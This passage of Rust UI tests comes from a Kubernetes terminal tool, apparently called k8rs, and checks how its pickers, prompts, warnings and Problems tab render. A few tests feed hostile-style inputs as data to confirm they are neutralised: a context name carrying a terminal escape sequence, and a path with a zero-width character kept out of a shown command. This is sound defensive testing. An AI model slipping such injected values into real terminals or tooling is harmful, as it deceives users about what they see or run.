        app.scope = Some("a-namespace-with-a-name-of-more-than-fifty-characters".into());
        press(&mut app, '/');
        press(&mut app, 'w');
        app.resources.error = Some(crate::k8s::Failure {
            kind: crate::k8s::ApiFailure::Denied,
            text: "httproutes is forbidden".into(),
        });
        let rows = screen(80, 24, &app);
        assert!(rows[19].starts_with("│ / w█ "), "{rows:#?}");
        press_key(&mut app, Enter);
        let all = screen(80, 24, &app).join("\n");
        assert!(all.contains("n  try one namespace   r  try again"), "{all}");
    }

    #[test]
    fn the_header_drops_the_namespace_only_while_a_cluster_wide_kind_is_shown() {
        let mut app = connected();
        app.tab = Tab::Resources;
        app.scope = Some("shop".into());
        let named = |app: &App| screen(80, 24, app)[0].contains("ns shop");
        app.resources.kind = crate::k8s::KindId::Pv;
        assert!(!named(&app));
        app.resources.kind = crate::k8s::KindId::Pvc;
        assert!(named(&app));
        app.resources.kind = crate::k8s::KindId::Pv;
        app.tab = Tab::Pods;
        assert!(named(&app));
    }

    #[test]
    fn picker_lists_all_namespaces_and_a_scope_shows_in_header_title_and_command() {
        let mut app = on_pods();
        app.picker = Some(crate::app::Picker {
            at: 1,
            name: Some("default".into()),
        });
        let rows = screen(80, 24, &app);
        let all = rows.join("\n");
        assert!(all.contains("╭─ Namespace ─"));
        assert!(all.contains("│  all namespaces "));
        assert!(all.contains("│▶ default "));
        assert!(all.contains(" ⏎ pick  esc ─╯"));
        assert!(rows[22].starts_with(" $ kubectl get namespaces "));
        app.picker = None;
        app.scope = Some("default".into());
        let rows = screen(80, 24, &app);
        assert!(rows[0].starts_with(" ⬢ k8rs │ v1.37.0  ns default "));
        assert!(rows[3].starts_with("╭─ Pods · namespace default · 0 ─"));
        assert!(rows[4].starts_with("│ NAMESPACE NAME "));
        let all = rows.join("\n");
        assert!(all.contains("No pods in namespace default."));
        assert!(all.contains("n  pick another namespace (demo and shop have pods)"));
        assert!(rows[22].starts_with(" $ kubectl get pods -n default "));
    }

    #[test]
    fn the_context_picker_marks_the_current_name_and_names_its_command_and_keys() {
        let mut app = on_pods();
        crate::app::open_contexts(
            &mut app,
            Ok((vec!["kind-k8rs".into(), "kind-test".into()], Clashes::new())),
            Default::default(),
            "kind-k8rs",
        );
        for (width, height) in [(80, 24), (120, 36)] {
            let rows = screen(width, height, &app);
            let all = rows.join("\n");
            assert!(all.contains("╭─ Context ─"));
            assert!(all.contains("│▶ kind-k8rs   current"));
            assert!(all.contains("│  kind-test "));
            assert!(all.contains(" ⏎ pick  p protect  A add file  esc ─╯"));
            let last = rows.len();
            assert!(rows[last - 2].starts_with(" $ kubectl config get-contexts "));
            assert!(rows[last - 1].starts_with("  j/k move"));
        }
        crate::app::open_contexts(
            &mut app,
            Ok((
                vec!["kind-k8rs".into(), "bad\x1b[2Jname".into()],
                Clashes::new(),
            )),
            Default::default(),
            "kind-k8rs",
        );
        let all = screen(80, 24, &app).join("\n");
        assert!(all.contains("bad[2Jname") && !all.contains('\x1b'));
        crate::app::open_contexts(
            &mut app,
            Err("no kubeconfig found".into()),
            Default::default(),
            "",
        );
        assert!(
            screen(80, 24, &app)
                .join("\n")
                .contains("no kubeconfig found")
        );
    }

    fn clashing(warnings: &[String]) -> App {
        let mut app = on_pods();
        let clashes = Clashes::from([("dev".to_owned(), warnings.to_vec())]);
        let names = vec!["dev".into(), "prod".into()];
        crate::app::open_contexts(&mut app, Ok((names, clashes)), Default::default(), "prod");
        app
    }

    #[test]
    fn a_clashing_context_is_marked_and_explained_only_while_highlighted() {
        let mut app = clashing(&["This context is from ~/b.yaml, but its cluster \"kubernetes\" is taken from ~/a.yaml. kubectl does the same.".to_owned()]);
        for (width, height) in [(80, 24), (120, 36)] {
            app.contexts.as_mut().unwrap().at = 1;
            let before = screen(width, height, &app);
            let all = before.join("\n");
            assert!(all.contains("│  dev   ! name clash "), "{all}");
            assert!(all.contains("│▶ prod   current "), "{all}");
            assert!(!all.contains("This context"));
            app.contexts.as_mut().unwrap().at = 0;
            let after = screen(width, height, &app);
            let all = after.join("\n");
            assert!(
                all.contains(
                    "│  ! This context is from ~/b.yaml, but its cluster \"kubernetes\" is    │"
                ),
                "{all}"
            );
            assert!(
                all.contains("│    taken from ~/a.yaml. kubectl does the same. "),
                "{all}"
            );
            let bottom = |rows: &[String]| {
                rows.iter()
                    .position(|r| r.contains(" ⏎ pick  p protect  A add file  esc ─╯"))
            };
            assert_eq!(bottom(&before), bottom(&after));
        }
    }

    #[test]
    fn the_current_clashing_context_carries_both_marks() {
        let mut app = clashing(&["why".to_owned()]);
        app.contexts.as_mut().unwrap().current = Some(0);
        let all = screen(80, 24, &app).join("\n");
        assert!(all.contains("dev   current · ! name clash "), "{all}");
    }

    #[test]
    fn a_warning_that_does_not_fit_ends_with_an_ellipsis_and_leaves_the_list() {
        let mut app = clashing(&vec!["word ".repeat(80); 4]);
        app.contexts.as_mut().unwrap().at = 0;
        let all = screen(80, 24, &app).join("\n");
        assert!(
            all.contains("▶ dev ") && all.contains("  prod   current"),
            "{all}"
        );
        assert!(
            all.contains("word…") && all.contains(" ⏎ pick  p protect  A add file  esc ─╯"),
            "{all}"
        );
    }

    #[test]
    fn many_contexts_leave_the_warning_and_the_highlighted_row_on_screen() {
        let mut app = clashing(&["why".to_owned()]);
        let names: Vec<String> = (0..60).map(|i| format!("ctx-{i:02}")).collect();
        let clashes = Clashes::from([("ctx-59".to_owned(), vec!["why".to_owned()])]);
        crate::app::open_contexts(&mut app, Ok((names, clashes)), Default::default(), "ctx-59");
        let all = screen(80, 24, &app).join("\n");
        assert!(
            all.contains("▶ ctx-59   current · ! name clash") && all.contains("│  ! why "),
            "{all}"
        );
    }

    #[test]
    fn a_scrollbar_says_that_the_context_picker_has_more_rows() {
        for (count, more) in [(60, true), (3, false)] {
            let mut app = clashing(&["why".to_owned()]);
            let names = (0..count).map(|i| format!("ctx-{i:02}")).collect();
            let marks = Default::default();
            crate::app::open_contexts(&mut app, Ok((names, Clashes::new())), marks, "ctx-00");
            let rows = screen(80, 24, &app);
            let at = rows.iter().position(|r| r.contains("▶ ctx-00")).unwrap();
            let all = rows.join("\n");
            assert_eq!(rows[at - 1..=at + 1].concat().contains('█'), more, "{all}");
        }
    }

    #[test]
    fn a_protected_context_is_marked_and_names_its_own_key() {
        let mut app = clashing(&["why".to_owned()]);
        app.marks = crate::marks::Marks::of(&["dev"]);
        app.contexts.as_mut().unwrap().current = Some(0);
        app.contexts.as_mut().unwrap().at = 0;
        let rows = screen(80, 24, &app);
        let all = rows.join("\n");
        assert!(
            all.contains("▶ dev   current · protected · ! name clash "),
            "{all}"
        );
        assert!(
            all.contains(" ⏎ pick  p unprotect  A add file  esc ─╯"),
            "{all}"
        );
        assert_eq!(
            rows[23].trim_end(),
            "  j/k move  ⏎ pick  p unprotect  A add file  esc close  ? help  q quit"
        );
        app.contexts.as_mut().unwrap().at = 1;
        assert!(
            screen(80, 24, &app)
                .join("\n")
                .contains(" ⏎ pick  p protect  A add file  esc ─╯")
        );
        app.help = true;
        assert!(
            screen(80, 24, &app)
                .join("\n")
                .contains("p                 protect / unprotect")
        );
    }

    #[test]
    fn the_picker_says_why_the_marks_could_not_be_read_or_written() {
        let mut app = on_pods();
        let names = vec!["dev".into(), "prod".into()];
        crate::app::open_contexts(
            &mut app,
            Ok((names, Clashes::new())),
            Default::default(),
            "dev",
        );
        let text = "~/.config/k8rs/marked-contexts could not be written (permission denied), so nothing changed.";
        app.mark_error = Some(text.into());
        let all = screen(80, 24, &app).join("\n");
        assert!(
            all.contains(
                "│  × ~/.config/k8rs/marked-contexts could not be written (permission   │"
            ),
            "{all}"
        );
        assert!(all.contains("so nothing changed."), "{all}");
        app.mark_error = None;
        app.file_error = Some("the list could not be written".into());
        let all = screen(80, 24, &app).join("\n");
        let line = "│  × the list could not be written                                     │";
        assert!(all.contains(line), "{all}");
        app.file_error = None;
        app.marks.unread = Some("could not be read".into());
        let all = screen(80, 24, &app).join("\n");
        assert!(all.contains("▶ dev   current · protected "), "{all}");
        assert!(all.contains("  prod   protected "), "{all}");
        assert!(all.contains("│  × could not be read "), "{all}");
        assert!(all.contains(" ⏎ pick  A add file  esc ─╯"), "{all}");
        app.help = true;
        assert!(!screen(80, 24, &app).join("\n").contains("unprotect"));
    }

    #[test]
    fn p_on_a_name_that_is_marked_itself_says_so_under_the_list_until_the_next_key() {
        use crate::app::handle_key;
        use ratatui::crossterm::event::{KeyCode, KeyEvent};
        let mut app = on_pods();
        let names = vec!["prod".into(), "prod".into()];
        crate::app::open_contexts(
            &mut app,
            Ok((names, Clashes::new())),
            Default::default(),
            "kind-k8rs",
        );
        app.marks = crate::marks::Marks::of(&["prod"]);
        let p = app.contexts.as_mut().unwrap();
        (p.names[1].id.file, p.at) = (Some("/c/izmir.yaml".into()), 1);
        p.names[1].listed = p.names[1].id.file.clone();
        for (width, height) in [(80, 24), (120, 36)] {
            handle_key(&mut app, KeyEvent::from(KeyCode::Char('p')));
            let all = screen(width, height, &app).join("\n");
            for line in [
                "│  × prod is protected by its name, in every file. Take that off on    │",
                "│    the prod without a file, or in ~/.config/k8rs/marked-contexts.    │",
            ] {
                assert!(all.contains(line), "{all}");
            }
            assert!(
                all.contains(" ⏎ pick  p unprotect  A add file  D remove file  esc ─╯"),
                "{all}"
            );
            handle_key(&mut app, KeyEvent::from(KeyCode::Char('j')));
            let all = screen(width, height, &app).join("\n");
            assert!(!all.contains("by its name"), "{all}");
        }
    }

    fn added(path: &str, names: Result<&[&str], &str>) -> crate::k8s::AddedContexts {
        crate::k8s::AddedContexts {
            path: path.into(),
            names: names
                .map(|names| names.iter().map(|n| (*n).to_owned()).collect())
                .map_err(str::to_owned),
            open_to_others: false,
            listed: Some(path.into()),
            found_too: false,
            is_dir: false,
        }
    }

    // The rows of docs/screens.md, with paths outside of the home directory.
    fn with_files(problem: Option<&str>) -> App {
        let mut app = on_pods();
        let admin: &[&str] = &["kubernetes-admin@kubernetes"];
        let files = vec![
            added("/m/clusters/ankara.yaml", Ok(admin)),
            added("/m/clusters/izmir.yaml", Ok(admin)),
            added("/m/clusters/old.yaml", Err("is not there")),
        ];
        let own = Ok((vec!["kind-k8rs".into()], Clashes::new()));
        let listed = (files, problem.map(str::to_owned));
        crate::app::open_contexts(&mut app, own, listed, "kind-k8rs");
        app
    }

    #[test]
    fn a_context_of_an_added_file_has_the_path_after_its_name() {
        let mut app = with_files(None);
        app.contexts.as_mut().unwrap().at = 2;
        for (width, height) in [(80, 24), (120, 36)] {
            let rows = screen(width, height, &app);
            let all = rows.join("\n");
            for row in [
                "│  kind-k8rs   current                                                 │",
                "│  kubernetes-admin@kubernetes   /m/clusters/ankara.yaml · protected   │",
                "│▶ kubernetes-admin@kubernetes   /m/clusters/izmir.yaml · protected    │",
                "│  /m/clusters/old.yaml   cannot be read                               │",
                " ⏎ pick  p unprotect  A add file  D remove file  esc ─╯",
            ] {
                assert!(all.contains(row), "{row}\n{all}");
            }
            let keys = rows[rows.len() - 1].split_whitespace().collect::<Vec<_>>();
            assert!(
                keys.join(" ")
                    .contains("p unprotect A add file D remove file"),
                "{all}"
            );
            assert!(!all.contains("is not there"), "{all}");
            let dollar = " $ kubectl --kubeconfig /m/clusters/izmir.yaml config get-contexts";
            assert!(rows[rows.len() - 2].starts_with(dollar), "{all}");
        }
    }

    #[test]
    fn a_file_that_others_can_read_has_a_line_under_each_of_its_rows() {
        let mut app = on_pods();
        let open = |mut file: crate::k8s::AddedContexts| {
            file.open_to_others = true;
            file
        };
        let files = vec![
            added("/m/clusters/ankara.yaml", Ok(&["dev"])),
            open(added("/m/clusters/izmir.yaml", Ok(&["dev", "prod"]))),
            open(added("/m/clusters/old.yaml", Err("is not valid YAML"))),
        ];
        let own = Ok((vec!["kind-k8rs".into()], Clashes::new()));
        crate::app::open_contexts(&mut app, own, (files, None), "kind-k8rs");
        for (width, height) in [(80, 24), (120, 36)] {
            for (at, file) in [(2, "izmir"), (3, "izmir"), (4, "old")] {
                app.contexts.as_mut().unwrap().at = at;
                let all = screen(width, height, &app).join("\n");
                let first =
                    format!("│  ! Other users of this computer can read /m/clusters/{file}.yaml. ");
                assert!(all.contains(&first), "{all}");
                assert!(all.contains("│    chmod 600 closes it. "), "{all}");
                assert!(!all.contains("name clash"), "{all}");
            }
            for at in [0, 1] {
                app.contexts.as_mut().unwrap().at = at;
                let all = screen(width, height, &app).join("\n");
                assert!(!all.contains("Other users"), "{all}");
            }
        }
    }

    #[test]
    fn a_file_without_contexts_says_why_and_offers_only_what_works() {
        let mut app = with_files(None);
        app.contexts.as_mut().unwrap().at = 3;
        for (width, height) in [(80, 24), (120, 36)] {
            let rows = screen(width, height, &app);
            let all = rows.join("\n");
            assert!(
                all.contains("▶ /m/clusters/old.yaml   cannot be read "),
                "{all}"
            );
            assert!(
                all.contains("│  × /m/clusters/old.yaml is not there. "),
                "{all}"
            );
            assert!(
                all.contains("── A add file  D remove file  esc ─╯"),
                "{all}"
            );
            let last = rows[rows.len() - 1].trim_end();
            assert!(
                !last.contains("pick") && !last.contains("protect"),
                "{last}"
            );
        }
        app.help = true;
        let all = screen(80, 24, &app).join("\n");
        assert!(
            !all.contains("pick the highlighted") && !all.contains("unprotect"),
            "{all}"
        );
        let row = "D                 take the file off the list";
        assert!(all.contains(row), "{all}");
        app.contexts.as_mut().unwrap().at = 0;
        assert!(!screen(80, 24, &app).join("\n").contains(row));
        app.help = false;
        assert!(!screen(80, 24, &app).join("\n").contains("remove file"));
    }

    // The text of docs/screens.md.
    #[test]
    fn d_on_the_file_of_the_connected_context_says_why_under_the_list() {
        use crate::app::handle_key;
        use ratatui::crossterm::event::{KeyCode, KeyEvent};
        let mut app = with_files(None);
        app.kubeconfig = Some("/m/clusters/izmir.yaml".into());
        app.contexts.as_mut().unwrap().at = 2;
        handle_key(&mut app, KeyEvent::from(KeyCode::Char('D')));
        for (width, height) in [(80, 24), (120, 36)] {
            let all = screen(width, height, &app).join("\n");
            for line in [
                "│  × k8rs is connected through this file. Pick a context of another    │",
                "│    file first.                                                       │",
            ] {
                assert!(all.contains(line), "{all}");
            }
        }
    }

    #[test]
    fn a_row_that_is_too_long_cuts_the_path_first_and_then_the_name() {
        let mut app = with_files(None);
        let name = "kubernetes-admin@kubernetes";
        let long = "n".repeat(60);
        let files = vec![
            added("/m/clusters/izmir.yaml", Ok(&[name])),
            added("/m/clusters/of/ankara.yaml", Ok(&[&long])),
        ];
        let current = crate::k8s::ContextId {
            file: Some("/m/clusters/izmir.yaml".into()),
            name: name.into(),
        };
        let own = Ok(Default::default());
        crate::app::open_contexts(&mut app, own, (files, None), &current);
        let all = screen(80, 24, &app).join("\n");
        let cut_name = format!("│  …{}   …/of/ankara.yaml · protected│", "n".repeat(36));
        for row in [
            "│▶ kubernetes-admin@kubernetes   …ters/izmir.yaml · current · protected│",
            &cut_name,
        ] {
            assert!(all.contains(row), "{row}\n{all}");
        }
    }

    #[test]
    fn two_long_names_of_one_file_that_differ_at_the_end_are_two_rows() {
        let mut app = on_pods();
        let arn = |name: &str| format!("arn:aws:eks:eu-central-1:123456789012:cluster/{name}");
        let (dev, prod) = (arn("dev"), arn("prod"));
        let files = vec![added("/m/clusters/eks.yaml", Ok(&[&dev, &prod]))];
        crate::app::open_contexts(&mut app, Ok(Default::default()), (files, None), "");
        for (width, height) in [(80, 24), (120, 36)] {
            let all = screen(width, height, &app).join("\n");
            assert!(all.contains("cluster/dev   …"), "{all}");
            assert!(all.contains("cluster/prod   …"), "{all}");
        }
    }

    #[test]
    fn what_is_wrong_with_the_list_or_the_own_kubeconfig_stands_under_every_row() {
        let mut long = with_files(Some("Only the first 50 files of X are read."));
        let mut closed = clashing(&[]);
        let text = "X could not be read (permission denied), so no added file is listed.";
        let own = || Ok((vec!["dev".to_owned(), "prod".to_owned()], Clashes::new()));
        let unread = (vec![], Some(text.to_owned()));
        crate::app::open_contexts(&mut closed, own(), unread, "prod");
        let mut broken = on_pods();
        let files = vec![
            added("/c/a.yaml", Ok(&["dev"])),
            added("/c/b.yaml", Ok(&["dev"])),
        ];
        let own = Err("the kubeconfig is not valid YAML".to_owned());
        crate::app::open_contexts(&mut broken, own, (files, None), "");
        for (app, line) in [
            (&mut long, "│  ! Only the first 50 files of X are read. "),
            (
                &mut closed,
                "│  × X could not be read (permission denied), so no added file is",
            ),
            (&mut broken, "│  × the kubeconfig is not valid YAML "),
        ] {
            for at in [0, 1] {
                app.contexts.as_mut().unwrap().at = at;
                for (width, height) in [(80, 24), (120, 36)] {
                    let all = screen(width, height, app).join("\n");
                    assert!(all.contains(line), "{line}\n{all}");
                    assert!(all.contains("▶ "), "{all}");
                }
            }
        }
    }

    // Nothing to pick, and still both reasons.
    #[test]
    fn without_any_context_the_picker_says_what_is_wrong_with_both() {
        let mut app = on_pods();
        let unread = (vec![], Some("X could not be read.".to_owned()));
        let own = Err("no kubeconfig found".to_owned());
        crate::app::open_contexts(&mut app, own, unread, "");
        let all = screen(80, 24, &app).join("\n");
        assert!(all.contains("no kubeconfig found"), "{all}");
        assert!(all.contains("× X could not be read."), "{all}");
    }

    #[test]
    fn the_command_of_the_picker_follows_the_row_and_never_the_open_context() {
        let mut app = with_files(None);
        app.kubeconfig = Some("/m/clusters/izmir.yaml".into());
        app.raw_context = "kubernetes-admin@kubernetes".into();
        let of = |file: &str| format!("kubectl --kubeconfig {file} config get-contexts");
        for (at, expected) in [
            (0, "kubectl config get-contexts".to_owned()),
            (1, of("/m/clusters/ankara.yaml")),
            (3, of("/m/clusters/old.yaml")),
        ] {
            app.contexts.as_mut().unwrap().at = at;
            assert_eq!(command(&app).to_string(), expected);
        }
        // Such a path goes into no command: it would read as another one, or start where k8rs did.
        for path in ["/c/a\u{200b}.yaml", "a.yaml"] {
            let files = vec![added(path, Err("is not a path that k8rs can use"))];
            crate::app::open_contexts(&mut app, Ok(Default::default()), (files, None), "");
            assert_eq!(command(&app).to_string(), "kubectl config get-contexts");
        }
    }

    #[test]
    fn a_long_name_with_marks_widens_the_picker_instead_of_losing_its_end() {
        let mut app = on_pods();
        let name = "gke_project_europe-west1_payments";
        crate::app::open_contexts(
            &mut app,
            Ok((vec![name.into()], Clashes::new())),
            Default::default(),
            name,
        );
        app.marks = crate::marks::Marks::of(&[name]);
        let all = screen(80, 24, &app).join("\n");
        assert!(
            all.contains(&format!("▶ {name}   current · protected ")),
            "{all}"
        );
    }

    fn prompt(ask: crate::app::Ask, shown: &str, typed: &str) -> crate::app::NamePrompt {
        crate::app::NamePrompt {
            ask,
            id: shown.into(),
            shown: shown.into(),
            name_clash: false,
            typed: typed.into(),
        }
    }

    #[test]
    fn the_name_prompt_names_enter_only_when_the_name_is_right() {
        use crate::app::Ask;
        let mut app = protected();
        app.name_prompt = Some(prompt(Ask::TurnWritesOn, "prod-eu", "prod"));
        let rows = screen(80, 24, &app);
        let all = rows.join("\n");
        assert!(all.contains("╭─ Writes are off · prod-eu ─"), "{all}");
        assert!(
            all.contains("│  This context is protected, so k8rs only reads here. "),
            "{all}"
        );
        assert!(all.contains("│  Context  prod-eu "), "{all}");
        assert!(all.contains("│  Name     prod▏ "), "{all}");
        assert!(all.contains("── esc keep them off ─╯"), "{all}");
        assert_eq!(rows[23].trim_end(), "  esc keep them off");
        app.name_prompt = Some(prompt(Ask::TurnWritesOn, "prod-eu", "prod-eu"));
        let all = screen(80, 24, &app).join("\n");
        assert!(
            all.contains("── ⏎ turn writes on   esc keep them off ─╯"),
            "{all}"
        );
    }

    #[test]
    fn removing_the_protection_says_what_that_changes_here() {
        use crate::app::Ask;
        let mut app = protected();
        let mut shows = |clash, read_only, text: &str| {
            let mut p = prompt(Ask::RemoveMark, "prod-eu", "prod-eu");
            p.name_clash = clash;
            app.read_only = read_only;
            app.name_prompt = Some(p);
            let all = screen(80, 24, &app).join("\n");
            assert!(
                all.contains("╭─ Remove the protection · prod-eu ─"),
                "{all}"
            );
            assert!(all.contains("── ⏎ remove   esc keep it ─╯"), "{all}");
            assert!(all.contains(text), "{all}");
        };
        shows(
            false,
            false,
            "able to change this cluster again, now and after every │",
        );
        shows(
            true,
            false,
            "Writes stay off here because of the name clash.",
        );
        shows(
            true,
            true,
            "Writes stay off here because of the name clash.",
        );
        shows(false, true, "Writes stay off now because of --read-only.");
    }

    #[test]
    fn the_longest_name_can_be_read_and_typed_at_80_columns() {
        use crate::app::Ask;
        let mut app = protected();
        let name = format!("{}END", "a".repeat(390));
        app.name_prompt = Some(prompt(Ask::TurnWritesOn, &name, &name));
        let all = screen(80, 24, &app).join("\n");
        assert_eq!(all.matches("aEND").count(), 2, "{all}");
        assert!(
            all.contains("aEND▏") && all.contains("⏎ turn writes on"),
            "{all}"
        );
    }

    #[test]
    fn removing_a_name_mark_says_that_opened_contexts_of_added_files_open_too() {
        use crate::app::Ask;
        let dir = std::env::temp_dir().join(format!("k8rs-reopen-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let file = crate::marks::MarksFile::new(dir.to_str(), None);
        let name = format!("{}END", "a".repeat(390));
        use crate::k8s::ContextId;
        let own = ContextId::from(name.as_str());
        let added = ContextId {
            file: Some("/c/a.yaml".into()),
            ..own.clone()
        };
        let mut app = protected();
        let mut told = |marks, id: &ContextId| {
            app.marks = marks;
            let mut p = prompt(Ask::RemoveMark, &name, &name);
            p.id = id.clone();
            app.name_prompt = Some(p);
            let all = screen(80, 24, &app).join("\n");
            assert!(all.contains("── ⏎ remove   esc keep it ─╯"), "{all}");
            assert!(all.contains("aEND▏"), "{all}");
            all.contains("│  This also opens it in the added files where you opened it before.")
        };
        assert!(!told(file.change(&own, true).0, &own));
        file.change(&own, false);
        file.change(&added, false);
        let (marks, _) = file.change(&own, true);
        assert!(told(marks.clone(), &own));
        assert!(!told(marks, &added));
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn the_name_prompt_of_an_added_file_names_the_file_too() {
        use crate::app::Ask;
        let mut app = protected();
        let long = format!("/c/{}/izmir.yaml", "d".repeat(300));
        for ask in [Ask::TurnWritesOn, Ask::RemoveMark] {
            let mut p = prompt(ask, "admin", "adm");
            p.id.file = Some("/c/izmir.yaml".into());
            app.name_prompt = Some(p);
            let rows = screen(80, 24, &app);
            let at = rows.iter().position(|r| r.contains("│  Context  admin "));
            let at = at.expect("the context");
            assert!(
                rows[at + 1].contains("│  File     /c/izmir.yaml "),
                "{rows:?}"
            );
            assert!(rows[at + 2].contains("│  Name     adm▏ "), "{rows:?}");
            let name = format!("{}END", "a".repeat(390));
            let mut p = prompt(ask, &name, &name);
            p.id.file = Some(long.clone().into());
            app.name_prompt = Some(p);
            let all = screen(80, 24, &app).join("\n");
            assert!(
                all.contains("│  File     …ddd") && all.contains("ddd/izmir.yaml "),
                "{all}"
            );
            assert_eq!(all.matches("aEND").count(), 2, "{all}");
            assert!(all.contains(" ─╯") && all.contains("── ⏎ "), "{all}");
        }
    }

    fn sample_findings() -> Vec<crate::rules::Finding> {
        use crate::rules::{Finding, Kind, Severity};
        let finding =
            |sev, ns: &str, name: &str, status: &str, why: &str, cmd: &'static str| Finding {
                severity: sev,
                kind: Kind::Pod,
                namespace: Some(ns.into()),
                name: name.into(),
                container: None,
                status: status.into(),
                why: why.into(),
                commands: vec![cmd.into()],
            };
        let long = "it crashed (exit code 1); Kubernetes waits longer before each restart, and this sentence keeps going until it is cut";
        vec![
            finding(
                Severity::Error,
                "demo",
                "api",
                "CrashLoopBackOff",
                long,
                "kubectl logs api -n demo --previous",
            ),
            finding(
                Severity::Warn,
                "shop",
                "worker",
                "Pending",
                "no node can accept it: Insufficient cpu",
                "kubectl describe pod worker -n shop",
            ),
        ]
    }

    fn on_problems() -> App {
        let mut app = on_pods();
        app.tab = Tab::Problems;
        app.pods_listed = true;
        app.problems.findings = sample_findings();
        app
    }

    #[test]
    fn problems_tab_lists_findings_cuts_long_text_and_follows_the_selection() {
        let wide = screen(120, 36, &on_problems());
        assert!(wide[3].starts_with("╭─ Problems · 2 · 1 error · 1 warning ─"));
        assert!(
            wide[4].starts_with("│▶× demo/api     CrashLoopBackOff · it crashed (exit code 1)")
        );
        assert!(wide[4].contains("and this se…│"));
        assert!(
            wide[5]
                .starts_with("│ ◷ shop/worker  Pending · no node can accept it: Insufficient cpu")
        );
        assert!(wide[34].starts_with(" $ kubectl logs api -n demo --previous "));
        assert!(
            wide[35].starts_with(
                "  l logs   d describe   y YAML   ⏎ detail   j/k move   ? help   q quit"
            )
        );
        let narrow = screen(80, 24, &on_problems());
        assert!(narrow[3].starts_with("╭─ Problems · 2 ─"));
        assert!(
            narrow[4].contains("it crashed (exit code 1); Kubernetes waits…│"),
            "{}",
            narrow[4]
        );
        let mut second = on_problems();
        second.selected = 1;
        assert!(screen(80, 24, &second)[22].starts_with(" $ kubectl describe pod worker -n shop "));
    }

    #[test]
    fn jobs_notes_sit_under_the_events_note_and_go_when_the_watch_recovers() {
        let mut app = on_problems();
        app.jobs_error = Some(Failure {
            kind: ApiFailure::Denied,
            text: "jobs is forbidden".into(),
        });
        let rows = screen(120, 36, &app);
        assert!(
            rows[4].starts_with(
                "│ Note  Jobs are denied (403: list + watch), so failed Jobs are not shown."
            ),
            "{}",
            rows[4]
        );
        assert!(rows[6].starts_with("│▶× demo/api"), "{}", rows[6]);
        app.events_error = Some(Failure {
            kind: ApiFailure::Denied,
            text: "events is forbidden".into(),
        });
        app.jobs_error = Some(Failure {
            kind: ApiFailure::Other("boom".into()),
            text: "boom".into(),
        });
        let both = screen(80, 24, &app);
        assert!(both[4].contains("Events are denied"), "{}", both[4]);
        assert!(
            both[5].contains("Jobs could not be read (boom)"),
            "{}",
            both[5]
        );
        assert!(both[7].starts_with("│▶× demo/api"), "{}", both[7]);
        app.events_error = None;
        app.jobs_error = None;
        assert!(!screen(80, 24, &app).join("\n").contains("Note"));
    }

    #[test]
    fn the_hpa_note_follows_the_jobs_note_and_goes_when_the_watch_recovers() {
        let mut app = on_problems();
        app.jobs_error = Some(Failure {
            kind: ApiFailure::Denied,
            text: "jobs is forbidden".into(),
        });
        app.hpas_error = Some(Failure {
            kind: ApiFailure::Denied,
            text: "horizontalpodautoscalers is forbidden".into(),
        });
        let rows = screen(120, 36, &app);
        assert!(rows[4].contains("Jobs are denied"), "{}", rows[4]);
        assert!(screen(80, 24, &app)[5].contains("so stuck HPAs are not shown."));
        assert!(
            rows[5].starts_with(
                "│ Note  HPAs are denied (403: list + watch), so stuck HPAs are not shown."
            ),
            "{}",
            rows[5]
        );
        assert!(rows[7].starts_with("│▶× demo/api"), "{}", rows[7]);
        app.hpas_error = Some(Failure {
            kind: ApiFailure::Other("boom".into()),
            text: "boom".into(),
        });
        let text = screen(120, 36, &app).join("\n");
        assert!(text.contains("HPAs could not be read (boom), so stuck HPAs may be missing."));
        app.hpas_error = None;
        assert!(
            !screen(120, 36, &app)
                .join("\n")
                .contains("HorizontalPodAutoscalers")
        );
    }

    #[test]
    fn a_job_finding_opens_a_popup_without_the_container_of_a_pod_with_the_same_name() {
        let mut app = on_problems();
        let mut job = app.problems.findings[0].clone();
        job.kind = crate::rules::Kind::Job;
        job.status = "BackoffLimitExceeded".into();
        job.commands = vec!["kubectl logs job/api -n demo".into()];
        app.problems.findings = vec![job];
        app.pods = vec![PodRow {
            namespace: "demo".into(),
            name: "api".into(),
            containers: vec![crate::k8s::ContainerRow {
                name: "pod-only".into(),
                ..crate::k8s::ContainerRow::default()
            }],
            ..PodRow::default()
        }];
        app.detail = true;
        let text = screen(120, 36, &app).join("\n");
        assert!(text.contains("BackoffLimitExceeded") && text.contains("kubectl logs job/api"));
        assert!(
            !text.contains("pod-only") && !text.contains("Where"),
            "{text}"
        );
    }

    #[test]
    fn denied_events_add_one_note_line_above_the_findings_that_still_show() {
        let mut app = on_problems();
        app.events_error = Some(Failure {
            kind: ApiFailure::Denied,
            text: "events is forbidden".into(),
        });
        for (w, h) in [(120, 36), (80, 24)] {
            let rows = screen(w, h, &app);
            assert!(
                rows[4].starts_with(
                    "│ Note  Events are denied (403: list + watch), so some problems are not shown."
                ),
                "{}",
                rows[4]
            );
            assert!(rows[6].starts_with("│▶× demo/api"), "{}", rows[6]);
        }
        app.creates_error = app.events_error.clone();
        assert!(!screen(80, 24, &app)[5].contains("Note"), "said once");
        app.events_error = None;
        assert!(screen(80, 24, &app)[4].contains("Note  Events are denied"));
        app.creates_error = None;
        app.events_error = Some(Failure {
            kind: ApiFailure::Other("boom".into()),
            text: "boom".into(),
        });
        let other = screen(80, 24, &app);
        assert!(
            other[4].contains("Events could not be read (boom)"),
            "{}",
            other[4]
        );
        app.events_error = None;
        assert!(!screen(80, 24, &app).join("\n").contains("Note"));
    }

    #[test]
    fn problems_popup_explains_the_finding_and_hides_where_at_80_columns() {
        let mut app = on_problems();
        app.detail = true;
        app.pods = vec![kind_pod("demo", "api", "CrashLoopBackOff", Health::Failing)];
        let wide = screen(120, 36, &app).join("\n");
        assert!(wide.contains("╭─ Problem · demo/api ─"));
        assert!(wide.contains("Status      × error · CrashLoopBackOff"));
        assert!(wide.contains("Where       node k8rs-control-plane   pod IP 10.244.0.7"));
        assert!(wide.contains("$ kubectl logs api -n demo --previous"));
        assert!(wide.contains("shows the output of the run that was stopped"));
        let narrow = screen(80, 24, &app);
        let all = narrow.join("\n");
        assert!(all.contains("╭─ Problem · demo/api ─"));
        assert!(!all.contains("Where"));
        assert_eq!(narrow[23].trim_end(), "  esc close  ? help  q quit");
    }

    #[test]
    fn problems_tab_says_loading_then_empty_then_unreadable() {
        let mut app = on_problems();
        app.problems.findings.clear();
        app.pods_listed = false;
        let loading = screen(80, 24, &app).join("\n");
        assert!(loading.contains("Reading pods and nodes…"));
        assert!(!loading.contains("Nothing needs attention"));
